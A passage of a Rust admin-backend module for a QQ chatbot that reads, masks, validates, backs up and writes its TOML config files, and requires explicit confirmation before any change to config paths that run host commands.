//! 配置读写：全量参数视图、按注释无损写回、校验后再落盘、热替换内存配置。
//!
//! 设计要点（都是为了"改配置不能把机器人改坏"）：
//!
//! 1. **先校验后落盘**：候选文本必须先反序列化成 `ModelConfig` 并通过
//!    `validate()`，失败时磁盘和内存都保持原样。
//! 2. **注释无损**：用 `toml_edit` 只改被点名的键，运维写在配置里的注释和空行
//!    不会因为一次网页保存被抹掉。
//! 3. **每次保存先备份**：改动前把原文件复制成 `*.bak.<时间戳>`，保留最近若干份，
//!    并提供一键回滚。
//! 4. **密钥不回显**：配置里的 Token 类字段读出时打码，写回时打码值表示"不修改"。

use super::{AdminState, ApiError, auth};
use crate::config;
use axum::Json;
use axum::extract::{Path as UrlPath, State};
use serde::Deserialize;
use serde_json::{Value, json};
use std::collections::BTreeMap;
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};
use surf::config_stamps;
use toml_edit::{Array, ArrayOfTables, DocumentMut, Item, Table, Value as TomlValue};

/// 主配置文件名（唯一做类型化校验与热重载的文件）。
const MAIN_CONFIG: &str = "bot.conf.toml";
/// 运行时覆盖配置：叠在主配置之上，落在可写的运行时目录里。
const OVERRIDE_CONFIG: &str = config::OVERRIDE_FILE;
/// 允许管理后台读写、且只允许这几个名字（防目录穿越）。
const MANAGED_FILES: &[&str] = &[
    "bot.conf.toml",
    "bot.conf.override.toml",
    "kovi.conf.toml",
    "kovi.plugin.toml",
];
/// 打码后回显的占位值。写回时等于这个值表示"不修改"。
const MASK: &str = "********";

/// 掩码占位值（模型页也要认它：前端只能拿到掩码，"填了掩码"= 不改密钥）。
pub(crate) fn mask_placeholder() -> &'static str {
    MASK
}
/// 通用 TOML 文件里按键名判断是否打码。
const SECRET_KEY_HINTS: &[&str] = &[
    "token",
    "access_token",
    "password",
    "secret",
    "api_key",
    "apikey",
    "cookie",
    "authorization",
    "credential",
];
/// 这些分区在启动时被一次性读进常驻结构，改完必须重启才生效。
///
/// 证据：`tools` 见 `model/tool_access.rs::initialize`，`model.intrinsic` /
/// `model.fallback` 见 `yunxi/intrinsic_runtime.rs::load`（`OnceLock`），
/// `model.turn_gate` 见 `yunxi/turn_gate_runtime.rs::install`（`OnceLock`），
/// `admin` 是本模块自己的监听地址。其余分区都在用到的当刻 `config::get()`。
const RESTART_SECTIONS: &[&str] = &[
    "admin",
    "tools",
    "model.intrinsic",
    "model.fallback",
    "model.turn_gate",
];
/// 备份保留份数。
const MAX_BACKUPS: usize = 20;
/// 单次写入的文本上限，避免把配置文件换成别的东西。
const MAX_CONFIG_BYTES: usize = 4 * 1024 * 1024;

/// 编译期生成、随进程内嵌的字段说明（见 tools/admin-docs/extract_config_docs.py）。
const CONFIG_DOCS: &str = include_str!("config_docs.json");

struct ManagedFile {
    name: &'static str,
    title: &'static str,
    description: &'static str,
    /// 是否是主配置（类型化校验 + 热重载）。
    typed: bool,
    /// 值视图：`effective` 显示合并后的生效值，`sparse` 只显示文件里写了的字段。
    view: &'static str,
    /// 是否属于"改完要重启"的文件。
    restart_required: bool,
}

const FILES: &[ManagedFile] = &[
    ManagedFile {
        name: "bot.conf.toml",
        title: "机器人配置",
        description: "芸汐自己的全部参数：人设、主动消息、记忆、Mind、模型、工具、通话等。保存后立即热加载。",
        typed: true,
        restart_required: false,
        view: "effective",
    },
    ManagedFile {
        name: "bot.conf.override.toml",
        title: "运行时覆盖配置",
        description: "只写需要覆盖主配置的字段。它落在可写的运行时目录里，发布新版本不会把它冲掉；生产环境的 current/ 是只读发布目录，长期生效的改动应写在这里。",
        typed: true,
        restart_required: false,
        view: "sparse",
    },
    ManagedFile {
        name: "kovi.conf.toml",
        title: "Kovi 框架配置",
        description: "框架侧参数：主管理员 QQ、副管理员、调试开关，以及连接 NapCat 的地址与 OneBot Token。",
        typed: false,
        restart_required: true,
        view: "sparse",
    },
    ManagedFile {
        name: "kovi.plugin.toml",
        title: "插件访问控制",
        description: "好友与群白名单、是否启用访问控制。仅在插件启动时读取。",
        typed: false,
        restart_required: true,
        view: "sparse",
    },
];

fn managed_file(name: &str) -> Result<&'static ManagedFile, ApiError> {
    FILES
        .iter()
        .find(|file| file.name == name)
        .ok_or_else(|| ApiError::not_found(format!("不支持的文件: {name}")))
}

/// 把用户传来的文件名解析成实际路径。
///
/// 只允许白名单里的裸文件名：不接受任何分隔符、`..` 或绝对路径，
/// 这样即便将来白名单被放宽也不会变成任意文件写入。
fn config_path(name: &str) -> Result<PathBuf, ApiError> {
    managed_file(name)?;
    if name.contains('/') || name.contains('\\') || name.contains("..") {
        return Err(ApiError::bad_request("文件名不合法"));
    }
    if name == OVERRIDE_CONFIG {
        return Ok(config::override_file_path());
    }
    Ok(PathBuf::from(name))
}

/// 这些改动路径落在哪些"需要重启才生效"的分区里。
fn restart_sections_hit(keys: &[String]) -> Vec<String> {
    let mut hit: Vec<String> = RESTART_SECTIONS
        .iter()
        .filter(|section| {
            keys.iter().any(|key| {
                let doc_path = key.replace("[]", "");
                doc_path == **section || doc_path.starts_with(&format!("{section}."))
            })
        })
        .map(|section| (*section).to_string())
        .collect();
    hit.sort();
    hit.dedup();
    hit
}

/// 目录是否可写（真的建一个探针文件再删掉，而不是猜权限位）。
pub(crate) fn directory_writable(dir: &Path) -> bool {
    if !dir.is_dir() {
        return false;
    }
    let probe = dir.join(format!(".yunxi-write-probe-{}", std::process::id()));
    match fs::write(&probe, b"") {
        Ok(()) => {
            let _ = fs::remove_file(&probe);
            true
        }
        Err(_) => false,
    }
}

/// 文件所在目录是否可写。
fn parent_writable(path: &Path) -> bool {
    let dir = match path.parent().filter(|dir| !dir.as_os_str().is_empty()) {
        Some(dir) => dir,
        None => Path::new("."),
    };
    directory_writable(dir)
}

/// `GET /api/config/files`
pub(crate) async fn list_files() -> Result<Json<Value>, ApiError> {
    let files: Vec<Value> = FILES
        .iter()
        .map(|file| {
            let path = config_path(file.name).unwrap_or_else(|_| PathBuf::from(file.name));
            let metadata = fs::metadata(&path).ok();
            json!({
                "name": file.name,
                "title_full": file.title,
                "view": file.view,
                "writable": parent_writable(&path),
                "path": path.display().to_string(),
                "title": file.title,
                "description": file.description,
                "typed": file.typed,
                "restart_required": file.restart_required,
                "exists": metadata.is_some(),
                "bytes": metadata.as_ref().map(fs::Metadata::len),
                "modified": metadata
                    .as_ref()
                    .and_then(|metadata| metadata.modified().ok())
                    .map(format_time),
                "backups": backups_of(&path).len(),
            })
        })
        .collect();
    Ok(Json(json!({
        "files": files,
        "main": MAIN_CONFIG,
        "restart_sections": RESTART_SECTIONS,
    })))
}

/// 读接口与写接口共用的"哪些键被打过码"清单。
///
/// 两个来源的并集：
///
/// 1. 类型化配置里 schema 标注的密钥（`mask_typed` 认得的那批）；
/// 2. **名字像密钥**的键（`is_secret_key`）——通用文件靠它，类型化文件里
///    serde 不认识、于是 `ModelConfig` 里没有对应字段的键也靠它。
///
/// 读和写必须用同一份清单：读的时候按它打码、写的时候按它还原。少了任何一半，
/// 前端原样回显的 `********` 就会被当成真值落盘（NapCat 的 `access_token` 一旦
/// 变成这八个星号，下一次重启就连不上 OneBot）。
fn masked_secret_paths(file: &ManagedFile, raw: &str) -> Vec<String> {
    let mut masked = Vec::new();
    if file.typed {
        let (_, typed) = mask_typed(effective_values());
        masked.extend(typed);
    }
    let mut parsed = if raw.trim().is_empty() {
        Value::Object(serde_json::Map::new())
    } else {
        parse_toml_value(raw).unwrap_or(Value::Object(serde_json::Map::new()))
    };
    mask_generic(&mut parsed, &mut Vec::new(), &mut masked);
    masked.sort();
    masked.dedup();
    masked
}

/// `GET /api/config/file/{name}`
pub(crate) async fn read_file(UrlPath(name): UrlPath<String>) -> Result<Json<Value>, ApiError> {
    let file = managed_file(&name)?;
    let path = config_path(&name)?;
    let raw = read_config_text(&path, file)?;

    let (values, masked) = if file.typed && file.view == "effective" {
        // 主配置页展示"合并覆盖后真正生效的值"，这样界面上看到的就是进程在用的。
        mask_typed(effective_values())
    } else {
        // 覆盖配置与框架配置展示"文件里真正写了什么"，否则看不出哪些字段被覆盖过。
        let parsed = if raw.trim().is_empty() {
            Value::Object(serde_json::Map::new())
        } else {
            parse_toml_value(&raw).map_err(ApiError::bad_request)?
        };
        if file.typed {
            mask_typed(parsed)
        } else {
            let mut parsed = parsed;
            let mut masked = Vec::new();
            mask_generic(&mut parsed, &mut Vec::new(), &mut masked);
            (parsed, masked)
        }
    };

    Ok(Json(json!({
        "name": file.name,
        "title": file.title,
        "description": file.description,
        "typed": file.typed,
        "view": file.view,
        "restart_required": file.restart_required,
        "writable": directory_writable(&path),
        "path": path.display().to_string(),
        // `raw` 也要打码，且必须与写回时的还原清单**同源**：前端把这个字段直接塞进
        // 编辑器，一边说"这些字段打了码"、一边原样回显密钥（NapCat 的 access_token、
        // admin.token、各种 *_api_key）等于把密钥放到屏幕、截图和浏览器缓存里；
        // 而清单不一致时，编辑器里那八个星号会被原样写回磁盘。
        "raw": mask_raw_secrets(&raw, &masked_secret_paths(file, &raw)),
        "values": values,
        "masked": masked,
        "file_paths": present_paths(&raw),
        "docs": if file.typed { docs() } else { Value::Null },
        "restart_sections": if file.typed { json!(RESTART_SECTIONS) } else { Value::Null },
        "modified": modified_at(&path),
    })))
}

#[derive(Deserialize)]
pub(crate) struct RawWrite {
    raw: String,
    /// 危险写入的确认回执（见 [`ConfirmReceipt`]）。
    #[serde(default)]
    confirm: Option<ConfirmReceipt>,
}

/// `PUT /api/config/file/{name}`：整文件覆盖（表单存不了的东西走这里）。
pub(crate) async fn write_raw(
    State(state): State<Arc<AdminState>>,
    UrlPath(name): UrlPath<String>,
    Json(body): Json<RawWrite>,
) -> Result<Json<Value>, ApiError> {
    let file = managed_file(&name)?;
    let path = config_path(&name)?;
    if body.raw.len() > MAX_CONFIG_BYTES {
        return Err(ApiError::bad_request("配置文本过大"));
    }

    // 显示侧把密钥打了码，所以整文件写回时必须把 `MASK` 还原成磁盘上的真值——否则
    // 管理员在原始编辑器里点一次保存，所有密钥就变成 `********` 落盘。这与 patch
    // 那条路的约定一致（那里遇到 MASK 直接跳过该字段）。
    //
    // 还原清单从 `masked_secret_paths` 来，与读接口**同一份**：不只是类型化文件，
    // `kovi.conf.toml`（`typed: false`，里面有连 NapCat 的 `access_token`）同样
    // 需要——它此前走的是 `body.raw.clone()`，于是"打开原始 TOML 点一次保存"就能
    // 把 OneBot 令牌写成八个星号，下一次重启机器人连不上 NapCat。
    let current = read_config_text(&path, file)?;
    let candidate_text =
        restore_masked_secrets(&body.raw, &current, &masked_secret_paths(file, &current));

    require_host_execution_confirmation(
        &state,
        &name,
        &current,
        &candidate_text,
        body.confirm.as_ref().map(|receipt| receipt.nonce.as_str()),
    )?;

    let validated = validate_candidate(file, &candidate_text)?;

    let backup = backup(&path)?;
    write_config_file(&path, &candidate_text)?;

    let mut reloaded = false;
    if let Some(config) = validated {
        config::install(config).map_err(ApiError::internal)?;
        reloaded = true;
    }
    // 整文件覆盖无法逐字段判断，按"文件级"记录：类型化文件只要有需重启的分区
    // 就整体记一次，宁可多提示一次也不要让改动静静地不生效。
    if file.typed {
        let sections: Vec<String> = RESTART_SECTIONS.iter().map(|s| (*s).to_string()).collect();
        state.note_pending_restart(&sections);
    }

    Ok(Json(json!({
        "ok": true,
        "reloaded": reloaded,
        "backup": backup.map(|path| file_name(&path)),
        "restart_required": file.restart_required,
        "pending_restart": state.pending_restart(),
    })))
}

#[derive(Deserialize)]
pub(crate) struct PatchRequest {
    /// 目标文件，缺省为主配置。
    #[serde(default)]
    file: Option<String>,
    /// `{"分组.字段": 新值}`。值会被写进 TOML 对应位置。
    changes: BTreeMap<String, Value>,
    /// 危险写入的确认回执：服务端先把 nonce 与改动指纹绑定发下去，
    /// 客户端确认后带回来。缺它时危险改动一律不落盘。
    #[serde(default)]
    confirm: Option<ConfirmReceipt>,
}

/// 危险写入的确认回执。
#[derive(Deserialize)]
pub(crate) struct ConfirmReceipt {
    nonce: String,
}

/// **会在宿主上执行命令**的配置路径。
///
/// 它们本身是正当功能（`world_sensors` 就是设计来跑 `systemctl is-active` 这类检查的），
/// 所以不是"禁掉"，而是"改它必须显式确认"。两条路径都指向宿主进程：
/// - `world_sensors.sensors` → `world_sensors.rs` 的 `sh -c`，且每轮重读配置，
///   改完下一个轮询周期就执行，**连重启都不需要**；
/// - `tools.mcp_servers` → 起一个由配置指定的子进程（命令、参数、环境变量都在里面）。
const HOST_EXECUTION_PATHS: &[&str] = &["world_sensors.sensors", "tools.mcp_servers"];

/// 一份配置文本里，宿主执行面各路径下的内容（只含**实际存在**的路径）。
fn host_execution_content(text: &str) -> BTreeMap<String, String> {
    let Ok(document) = text.parse::<DocumentMut>() else {
        return BTreeMap::new();
    };
    let mut out = BTreeMap::new();
    for path in HOST_EXECUTION_PATHS {
        let mut item: Option<&Item> = None;
        for (index, segment) in path.split('.').enumerate() {
            item = if index == 0 {
                document.get(segment)
            } else {
                item.and_then(|current| current.get(segment))
            };
            if item.is_none() {
                break;
            }
        }
        if let Some(item) = item {
            out.insert((*path).to_string(), item.to_string());
        }
    }
    out
}

/// 候选文本相对当前文本，在宿主执行面上有没有**实际差别**。
///
/// 返回 `Some((改动过的路径, 绑定候选内容的指纹))`；执行面没动就是 `None`。
///
/// 为什么比对"内容"而不是"键名"：三种写法都能换掉要执行的命令——改
/// `…[].command`、替换整个数组、替换它的祖先段。按内容比对把这三条一起覆盖，
/// 而只改同一段里的普通字段（阈值、enabled）不会触发确认——确认弹窗一旦天天
/// 出现，人就会闭眼点确认。
pub(crate) fn host_execution_change(
    current: &str,
    candidate: &str,
) -> Option<(Vec<String>, String)> {
    use sha2::{Digest, Sha256};
    let before = host_execution_content(current);
    let after = host_execution_content(candidate);
    let mut changed: Vec<String> = HOST_EXECUTION_PATHS
        .iter()
        .filter(|path| before.get(**path) != after.get(**path))
        .map(|path| (*path).to_string())
        .collect();
    if changed.is_empty() {
        return None;
    }
    changed.sort();
    let mut hasher = Sha256::new();
    for path in &changed {
        hasher.update(path.as_bytes());
        hasher.update(b"\x1f");
        if let Some(value) = after.get(path) {
            hasher.update(value.as_bytes());
        }
        hasher.update(b"\x1e");
    }
    let digest = hasher.finalize();
    let mut fingerprint = String::with_capacity(digest.len() * 2);
    for byte in digest {
        fingerprint.push_str(&format!("{byte:02x}"));
    }
    Some((changed, fingerprint))
}

/// 危险写入的**统一确认门**：三个落盘入口（按字段改、整文件覆盖、恢复备份）共用。
///
/// 放在一个函数里而不是各自实现，是因为"只堵了一条路"正是这类门禁最典型的失效
/// 方式——面板上任何一条能改到执行面的路径漏掉，前面做的就都白做。
fn require_host_execution_confirmation(
    state: &Arc<AdminState>,
    file_name: &str,
    current: &str,
    candidate: &str,
    confirm: Option<&str>,
) -> Result<(), ApiError> {
    let Some((changed, fingerprint)) = host_execution_change(current, candidate) else {
        return Ok(());
    };
    let confirmed = confirm
        .map(|nonce| state.consume_config_confirmation(nonce, &fingerprint))
        .unwrap_or(false);
    if confirmed {
        // 确认过就留一条审计：谁在什么时候把哪条命令写进了配置，事后能查。
        println!(
            "[INFO] 管理后台：宿主执行面配置写入已确认（{}，文件 {file_name}）",
            changed.join("、")
        );
        return Ok(());
    }
    Err(ApiError::confirmation_required(
        format!(
            "这次改动会写进在宿主上执行命令的配置（{}），确认后才会落盘",
            changed.join("、")
        ),
        &changed,
        state.issue_config_confirmation(&fingerprint),
        auth::CHALLENGE_TTL.as_secs(),
    ))
}

/// 把改动应用到一份 TOML 文本上，返回 `(新文本, 已改字段, 被跳过字段)`。
///
/// 纯函数：不碰磁盘、不读全局配置。"改了之后磁盘上会是什么"这件事因此可以直接
/// 断言——模型页那条链路（表单 → 档案 → `[server_config]`）就靠它落盘。
pub(crate) fn changed_document(
    raw: &str,
    changes: &BTreeMap<String, Value>,
) -> Result<(String, Vec<String>, Vec<String>), ApiError> {
    let mut document = raw
        .parse::<DocumentMut>()
        .map_err(|error| ApiError::bad_request(format!("现有配置无法解析为 TOML: {error}")))?;
    let mut applied = Vec::new();
    let mut skipped = Vec::new();
    for (key, value) in changes {
        // 打码值等于"这个密钥我不改"，不能把 ******** 真的写进配置。
        if value.as_str() == Some(MASK) {
            skipped.push(key.clone());
            continue;
        }
        apply_change(&mut document, key, value)
            .map_err(|error| ApiError::bad_request(format!("{key}: {error}")))?;
        applied.push(key.clone());
    }
    applied.sort();
    skipped.sort();
    Ok((document.to_string(), applied, skipped))
}

/// `POST /api/config/patch`：按字段改主配置。
pub(crate) async fn patch(
    State(state): State<Arc<AdminState>>,
    Json(body): Json<PatchRequest>,
) -> Result<Json<Value>, ApiError> {
    let name = body.file.as_deref().unwrap_or(MAIN_CONFIG);
    let outcome = apply_changes(
        &state,
        name,
        body.changes,
        body.confirm.as_ref().map(|receipt| receipt.nonce.as_str()),
    )
    .await?;
    Ok(Json(outcome))
}

/// 按字段改一份配置文件的实现（HTTP 处理器与模型页共用）。
///
/// `name` 是受管文件名；`changes` 是 `{"分组.字段": 新值}`。返回体与
/// `POST /api/config/patch` 的响应一致，两个入口给出同样的回执。
pub(crate) async fn apply_changes(
    state: &Arc<AdminState>,
    name: &str,
    changes: BTreeMap<String, Value>,
    confirm: Option<&str>,
) -> Result<Value, ApiError> {
    let file = managed_file(name)?;
    let path = config_path(name)?;
    if changes.is_empty() {
        return Err(ApiError::bad_request("没有要修改的字段"));
    }

    // 宿主执行面的写入必须先拿到一次性确认回执。判据是**候选文本与当前文本在执行面上
    // 的内容差**，所以改命令、整段替换、把命令删掉都要确认，而只改同段的普通字段不用。
    let raw = read_config_text(&path, file)?;
    let (candidate, applied, skipped) = changed_document(&raw, &changes)?;
    if candidate.len() > MAX_CONFIG_BYTES {
        return Err(ApiError::bad_request("配置文本过大"));
    }

    require_host_execution_confirmation(state, name, &raw, &candidate, confirm)?;

    let validated = validate_candidate(file, &candidate)?;

    if applied.is_empty() {
        return Ok(json!({
            "ok": true,
            "changed": [],
            "skipped": skipped,
            "reloaded": false,
            "message": "没有实际改动",
        }));
    }

    let backup = backup(&path)?;
    write_config_file(&path, &candidate)?;

    let mut reloaded = false;
    if let Some(config) = validated {
        config::install(config).map_err(ApiError::internal)?;
        reloaded = true;
    }
    if file.typed {
        state.note_pending_restart(&restart_sections_hit(&applied));
    }

    // 覆盖配置返回稀疏视图（文件里写了什么），主配置返回生效值。
    let (values, masked) = if file.typed && file.view == "effective" {
        mask_typed(effective_values())
    } else {
        let mut values = parse_toml_value(&candidate).unwrap_or(Value::Null);
        let mut masked = Vec::new();
        if file.typed {
            let (masked_values, paths) = mask_typed(values);
            values = masked_values;
            masked = paths;
        } else {
            let mut parsed = values;
            mask_generic(&mut parsed, &mut Vec::new(), &mut masked);
            values = parsed;
        }
        (values, masked)
    };

    // 响应里的 `raw` 是**落盘后的整份文件**，必须和读接口一样打码：`admin.token`、
    // `server_config.api_key`、NapCat 的 `access_token` 都在这份文本里，明文回显
    // 等于把密钥送进 devtools、浏览器缓存和任何日志代理。读接口一直在打码，
    // 只有这里漏了。
    let raw = mask_raw_secrets(&candidate, &masked_secret_paths(file, &candidate));

    Ok(json!({
        "ok": true,
        "changed": applied,
        "skipped": skipped,
        "reloaded": reloaded,
        "restart_required": file.restart_required,
        "pending_restart": state.pending_restart(),
        "backup": backup.map(|path| file_name(&path)),
        "raw": raw,
        "values": values,
        "masked": masked,
    }))
}

/// `POST /api/config/reload`：按磁盘内容重新加载内存配置。
pub(crate) async fn reload() -> Result<Json<Value>, ApiError> {
    let config =
        config::reload_from_disk().map_err(|error| ApiError::bad_request(format!("{error:#}")))?;
    let (values, masked) = mask_typed(serde_json::to_value(&config).unwrap_or(Value::Null));
    Ok(Json(json!({
        "ok": true,
        "values": values,
        "masked": masked,
    })))
}

/// `GET /api/config/backups`
pub(crate) async fn list_backups() -> Result<Json<Value>, ApiError> {
    let mut all = Vec::new();
    for file in FILES {
        for backup in backups_of(&config_path(file.name)?) {
            all.push(json!({
                "file": file.name,
                "name": file_name(&backup),
                "bytes": fs::metadata(&backup).ok().map(|meta| meta.len()),
                "modified": modified_at(&backup),
            }));
        }
    }
    Ok(Json(json!({ "backups": all, "keep": MAX_BACKUPS })))
}

#[derive(Deserialize)]
pub(crate) struct RestoreRequest {
    name: String,
    /// 危险写入的确认回执（见 [`ConfirmReceipt`]）。
    #[serde(default)]
    confirm: Option<ConfirmReceipt>,
}

/// `POST /api/config/restore`：回滚到某个备份。
pub(crate) async fn restore_backup(
    State(state): State<Arc<AdminState>>,
    Json(body): Json<RestoreRequest>,
) -> Result<Json<Value>, ApiError> {
    let backup_path = resolve_backup(&body.name)?;
    let target_name = backup_target(&body.name)
        .ok_or_else(|| ApiError::bad_request("无法从备份名推断目标文件"))?;
    let file = managed_file(&target_name)?;
    let target = config_path(&target_name)?;

    let raw = fs::read_to_string(&backup_path)
        .map_err(|error| ApiError::internal(format!("无法读取备份: {error}")))?;

    // 恢复备份同样是"把一份文本写进配置"：老备份里可能带着当时能执行的命令，
    // 所以它也要过同一道确认门，否则绕过方式就只剩"先备份、再恢复"。
    let current = read_config_text(&target, file)?;
    require_host_execution_confirmation(
        &state,
        &target_name,
        &current,
        &raw,
        body.confirm.as_ref().map(|receipt| receipt.nonce.as_str()),
    )?;

    let validated = validate_candidate(file, &raw)?;

    let backup = backup(&target)?;
    write_config_file(&target, &raw)?;
    let mut reloaded = false;
    if let Some(config) = validated {
        config::install(config).map_err(ApiError::internal)?;
        reloaded = true;
    }

    if file.typed {
        let sections: Vec<String> = RESTART_SECTIONS.iter().map(|s| (*s).to_string()).collect();
        state.note_pending_restart(&sections);
    }

    Ok(Json(json!({
        "ok": true,
        "restored": body.name,
        "pending_restart": state.pending_restart(),
        "file": target_name,
        "reloaded": reloaded,
        "rollback_backup": backup.map(|path| file_name(&path)),
        "restart_required": file.restart_required,
    })))
}

// ---------------------------------------------------------------- 内部实现

fn format_time(time: std::time::SystemTime) -> String {
    let datetime: chrono::DateTime<chrono::Local> = time.into();
    datetime.format("%Y-%m-%d %H:%M:%S").to_string()
}

fn modified_at(path: &Path) -> Option<String> {
    fs::metadata(path)
        .ok()
        .and_then(|metadata| metadata.modified().ok())
        .map(format_time)
}

fn file_name(path: &Path) -> String {
    path.file_name()
        .map(|name| name.to_string_lossy().to_string())
        .unwrap_or_default()
}

fn read_config_text(path: &Path, _file: &ManagedFile) -> Result<String, ApiError> {
    match fs::read_to_string(path) {
        Ok(text) => Ok(text),
        // 还没创建的文件按空内容展示：后台允许"从此处创建它"，
        // 而不是把一个打不开的页签留给运维。
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => Ok(String::new()),
        Err(error) => Err(ApiError::bad_request(format!(
            "无法读取 {}: {error}",
            path.display()
        ))),
    }
}

/// 校验候选文本；类型化文件返回解析结果，其余只查语法。失败时无副作用。
fn validate_candidate(
    file: &ManagedFile,
    source: &str,
) -> Result<Option<config::ModelConfig>, ApiError> {
    validate_candidate_with_override(file, source, &config::override_file_path())
}

/// [`validate_candidate`] 的实现，覆盖文件路径由调用方给出（便于测试）。
fn validate_candidate_with_override(
    file: &ManagedFile,
    source: &str,
    override_path: &Path,
) -> Result<Option<config::ModelConfig>, ApiError> {
    if !file.typed {
        parse_toml_value(source).map_err(ApiError::bad_request)?;
        return Ok(None);
    }
    let validated = if file.name == OVERRIDE_CONFIG {
        // 覆盖配置是稀疏的，必须与主配置合并后再校验。
        config::validate_override_candidate(source)
    } else {
        // 主配置必须与磁盘上现存的运行时覆盖合并后再校验：那才是这次写入之后重新
        // 加载会得到的配置。单独校验不仅会误判跨段规则，还会让 `install` 把覆盖
        // 从内存里挤掉（磁盘上还在），要等下次重启才回来。
        config::validate_main_candidate_with_override(source, override_path)
    }
    .map_err(|error| ApiError::bad_request(format!("{error:#}")))?;

    // 未知键在这里**直接拒收**，而不是像启动时那样只告警。
    //
    // 理由：`ModelConfig` 没有 `deny_unknown_fields`，未知键会被 serde 静默忽略，
    // 于是"保存成功、界面上也查得到、运行时却毫无变化"——这是最难排查的一类问题。
    // 启动时不能拒绝（老配置可能留着已废弃的键，拒绝启动会让升级变得危险），但
    // **写盘这一刻**是唯一能拦住它的地方：管理员就在界面前，可以立刻改对。
    // 位置选在这个函数而不是三个调用点，是因为整文件保存、按字段 patch 与恢复备份
    // 都从这里过，改一处三条路一起受保护。
    let unknown = config::unknown_keys_in_source(source);
    if !unknown.is_empty() {
        let listed = unknown
            .iter()
            .map(|key| format!("`{key}`"))
            .collect::<Vec<_>>()
            .join("、");
        return Err(ApiError::bad_request(format!(
            "{} 里有不被识别的配置键：{listed}。它们会被静默忽略（运行时毫无变化），\
             所以没有保存。请检查拼写、或确认这些键是否写在了正确的段落里。",
            file.name
        )));
    }

    Ok(Some(validated))
}

/// 写盘失败时补一句"为什么"，避免只留一个 EROFS。
fn write_hint(path: &Path, error: &std::io::Error) -> ApiError {
    let message = format!("无法写入 {}: {error}", path.display());
    match error.kind() {
        std::io::ErrorKind::PermissionDenied | std::io::ErrorKind::ReadOnlyFilesystem => {
            ApiError::bad_request(format!(
                "{message}；这个目录在当前部署里是只读的（发布目录不可变），\
                 请改用「运行时覆盖配置」，或从部署流程里更新主配置"
            ))
        }
        _ => ApiError::internal(message),
    }
}

/// 内存里正在生效的配置（包含没写进文件的默认值）。
fn effective_values() -> Value {
    serde_json::to_value(config::get()).unwrap_or(Value::Null)
}

fn docs() -> Value {
    serde_json::from_str(CONFIG_DOCS).unwrap_or(Value::Null)
}

fn parse_toml_value(source: &str) -> Result<Value, String> {
    let parsed: kovi::toml::Value =
        kovi::toml::from_str(source).map_err(|error| format!("不是合法的 TOML: {error}"))?;
    serde_json::to_value(parsed).map_err(|error| format!("无法转换为 JSON: {error}"))
}

/// 把生效配置里的密钥字段打码，并返回被打码的字段路径。
fn mask_typed(mut values: Value) -> (Value, Vec<String>) {
    let mut masked = Vec::new();
    let secret_paths: Vec<String> = docs()
        .get("fields")
        .and_then(Value::as_object)
        .map(|fields| {
            fields
                .iter()
                .filter(|(_, entry)| entry.get("secret").and_then(Value::as_bool) == Some(true))
                .map(|(path, _)| path.clone())
                .collect()
        })
        .unwrap_or_default();

    // 配置结构里另有名字带 token 的字段（例如 bridge_token_env），
    // 它们指向环境变量而不是密钥本身，所以只按显式标注打码。
    let mut paths: Vec<Vec<String>> = secret_paths
        .iter()
        .map(|path| path.split('.').map(str::to_string).collect())
        .collect();
    paths.extend(discover_secret_paths(&values));
    paths.sort();
    paths.dedup();

    for path in paths {
        if let Some(slot) = value_at_mut(&mut values, &path)
            && slot.as_str().is_some_and(|text| !text.is_empty())
        {
            *slot = Value::String(MASK.to_string());
            masked.push(path.join("."));
        }
    }
    (values, masked)
}

/// 按点分路径定位 TOML 里的一个条目（不存在就返回 None）。
///
/// **数组表要能穿过去。** 原来这里是一行
/// `current = current.as_table_like_mut()?.get_mut(segment)?`，而
/// `ArrayOfTables` 的 `as_table_like_mut()` 返回 `None`（toml_edit 的既定行为）——
/// 于是 `[[tools.mcp_servers]]` 之后**整条路径断在那里**：
/// `mask_raw_secrets` 拿到密钥路径却打不上码，`changed` 只由别的路径撑着，
/// 最终把**含明文密钥的 `raw` 原样返回**给浏览器。
///
/// 元素是 `Table` 而不是 `Item`，所以不能靠"把 `&mut Table` 重新借成 `&mut Item`"
/// 来绕——改成递归：遇到数组表就把下标消费掉，再进元素里取下一段。
fn item_at_toml_path<'a>(document: &'a mut DocumentMut, path: &[&str]) -> Option<&'a mut Item> {
    descend_item(document.as_item_mut(), path)
}

/// [`item_at_toml_path`] 的递归主体：`path` 是**还没消费**的段。
fn descend_item<'a>(item: &'a mut Item, path: &[&str]) -> Option<&'a mut Item> {
    let Some((segment, rest)) = path.split_first() else {
        return Some(item);
    };
    // 先判类型再借：`if let Some(tables) = ..` 会把可变借用活到整个块，
    // 后面那条 `as_table_like_mut()` 就借不动了（E0499）。
    if matches!(item, Item::ArrayOfTables(_)) {
        // 数组表上的一段是**下标**；真正的键在元素（`Table`）里。
        let position: usize = segment.parse().ok()?;
        let table = item.as_array_of_tables_mut()?.get_mut(position)?;
        let (key, key_rest) = rest.split_first()?;
        return descend_item(table.get_mut(key)?, key_rest);
    }
    let next = item.as_table_like_mut()?.get_mut(segment)?;
    descend_item(next, rest)
}

/// 按点分路径读出一份 TOML 里的值（不存在就返回 None）。
///
/// **必须与 [`item_at_toml_path`] 认识同一批路径**，否则打码与还原会不对称：
/// `restore_masked_secrets` 拿它读磁盘上的旧值，读不到就 `continue`，
/// 于是 `MASK` 留在候选文本里被写进磁盘——**一个 API key 就变成了 `********`**。
/// 这一条是修 `item_at_toml_path` 时顺出来的：只修写侧会让"读旧值"读不到，
/// 把一次"少打一个码"换成一次"写坏配置"。
fn value_at_toml_path(document: &DocumentMut, path: &[&str]) -> Option<TomlValue> {
    descend_value(document.as_item(), path)
}

/// [`value_at_toml_path`] 的递归主体；与 [`descend_item`] 同构（只读版本）。
fn descend_value(item: &Item, path: &[&str]) -> Option<TomlValue> {
    let Some((segment, rest)) = path.split_first() else {
        return item.as_value().cloned();
    };
    if let Some(tables) = item.as_array_of_tables() {
        let position: usize = segment.parse().ok()?;
        let table = tables.get(position)?;
        let (key, key_rest) = rest.split_first()?;
        return descend_value(table.get(key)?, key_rest);
    }
    descend_value(item.as_table_like()?.get(segment)?, rest)
}

/// 把 `raw` 文本里被点名的密钥值换成 `MASK`（显示用）。
///
/// 用 `toml_edit` 而不是字符串替换：只动点名的键，注释与空行原样保留；路径在本文件里
/// 不存在（例如密钥只写在覆盖配置里）就跳过。
fn mask_raw_secrets(raw: &str, masked: &[String]) -> String {
    if masked.is_empty() || raw.trim().is_empty() {
        return raw.to_string();
    }
    let Ok(mut document) = raw.parse::<DocumentMut>() else {
